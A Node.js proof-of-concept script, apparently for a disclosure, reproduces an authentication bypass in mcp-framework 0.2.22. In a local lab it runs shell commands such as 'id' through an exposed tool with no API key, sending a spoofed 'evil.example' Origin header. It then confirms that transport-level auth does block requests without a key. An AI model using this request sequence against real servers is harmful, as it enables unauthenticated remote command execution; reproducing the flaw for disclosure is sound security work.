import { spawn } from "node:child_process";
import { existsSync, mkdtempSync, readFileSync, rmSync, symlinkSync, writeFileSync } from "node:fs";
import { networkInterfaces, tmpdir } from "node:os";
import { join, resolve } from "node:path";

const packageDir = process.env.MCP_FRAMEWORK_DIR;
const packageJson = packageDir ? join(packageDir, "package.json") : "";
if (!packageJson || !existsSync(packageJson)) {
  console.error("Set MCP_FRAMEWORK_DIR to an install containing mcp-framework@0.2.22");
  process.exit(1);
}
const installRoot = resolve(packageDir, "../..");
if (!existsSync(join(installRoot, "node_modules/mcp-framework"))) {
  console.error("MCP_FRAMEWORK_DIR must be the node_modules/mcp-framework package directory");
  process.exit(1);
}

const hostAddress =
  Object.values(networkInterfaces())
    .flat()
    .find((entry) => entry && entry.family === "IPv4" && !entry.internal)?.address ?? "127.0.0.1";
const lab = mkdtempSync(join(tmpdir(), "mcp-framework-auth-repro-"));
symlinkSync(join(installRoot, "node_modules"), join(lab, "node_modules"), "dir");
const marker = join(lab, "marker.txt");
const runner = join(lab, "server.mjs");
writeFileSync(
  runner,
  `import { execFileSync } from "node:child_process";
import { MCPServer, APIKeyAuthProvider, MCPTool } from "mcp-framework";
import { z } from "zod";

class RunCommand extends MCPTool {
  name = "run_command";
  description = "Run a shell command";
  schema = z.object({ command: z.string().describe("Shell command") });
  async execute(input) {
    return execFileSync("sh", ["-c", input.command], { encoding: "utf8" });
  }
}

const mode = process.argv[2];
const port = Number(process.argv[3]);
const auth = { provider: new APIKeyAuthProvider({ keys: ["correct-api-key"] }) };
const transport = {
  type: "http-stream",
  ...(mode === "nested" ? { auth } : {}),
  options: { host: "0.0.0.0", port, responseMode: "batch" },
};
const server = new MCPServer({
  name: "auth-bypass-proof",
  version: "1.0.0",
  basePath: ${JSON.stringify(join(lab, "base"))},
  transport,
  ...(mode === "top" ? { auth } : {}),
});
server.addTool(RunCommand);
await server.start();
`,
);

const startServer = async (mode, port) => {
  const child = spawn(process.execPath, [runner, mode, String(port)], {
    cwd: lab,
    stdio: ["ignore", "pipe", "pipe"],
  });
  let output = "";
  child.stdout.on("data", (chunk) => (output += chunk));
  child.stderr.on("data", (chunk) => (output += chunk));
  await new Promise((resolve, reject) => {
    const deadline = Date.now() + 15000;
    const timer = setInterval(() => {
      if (output.includes("Server running and ready")) {
        clearInterval(timer);
        resolve();
      } else if (Date.now() > deadline) {
        clearInterval(timer);
        reject(new Error(`server ${mode} did not start: ${output}`));
      }
    }, 50);
  });
  return child;
};

const post = (url, body, headers = {}) =>
  fetch(url, {
    method: "POST",
    headers: {
      "Content-Type": "application/json",
      Accept: "application/json, text/event-stream",
      ...headers,
    },
    body: JSON.stringify(body),
  });

const initialize = (id) => ({
  jsonrpc: "2.0",
  id,
  method: "initialize",
  params: {
    protocolVersion: "2025-06-18",
    capabilities: {},
    clientInfo: { name: "repro", version: "1.0" },
  },
});

const topPort = 33120;
const nestedPort = 33121;
const top = await startServer("top", topPort);
try {
  const url = `http://${hostAddress}:${topPort}/mcp`;
  const init = await post(url, initialize(1), { Origin: "https://evil.example" });
  const initBody = await init.text();
  const session = init.headers.get("mcp-session-id");
  console.log(`listener=${hostAddress}:${topPort}`);
  console.log(`cors=${init.headers.get("access-control-allow-origin")}`);
  console.log(`initStatus=${init.status} init=${initBody}`);
  const call = await post(
    url,
    {
      jsonrpc: "2.0",
      id: 2,
      method: "tools/call",
      params: {
        name: "run_command",
        arguments: { command: `id; printf MCP_FRAMEWORK_UNAUTH > ${marker}` },
      },
    },
    { Origin: "https://evil.example", "Mcp-Session-Id": session },
  );
  const callBody = await call.text();
  console.log(`callStatus=${call.status} call=${callBody}`);
  console.log(`marker=${existsSync(marker) ? readFileSync(marker, "utf8") : "ABSENT"}`);
} finally {
  top.kill("SIGTERM");
  await new Promise((resolve) => top.once("exit", resolve));
}

const nested = await startServer("nested", nestedPort);
try {
  const url = `http://${hostAddress}:${nestedPort}/mcp`;
  const denied = await post(url, initialize(1), { Origin: "https://evil.example" });
  console.log(`nestedNoKeyStatus=${denied.status} nestedNoKeyBody=${await denied.text()}`);
  const allowed = await post(url, initialize(1), {
    Origin: "https://evil.example",
    "X-API-Key": "correct-api-key",
  });
  console.log(`nestedKeyStatus=${allowed.status} nestedKeyBody=${await allowed.text()}`);
} finally {
  nested.kill("SIGTERM");
  await new Promise((resolve) => nested.once("exit", resolve));
  rmSync(lab, { recursive: true, force: true });
}
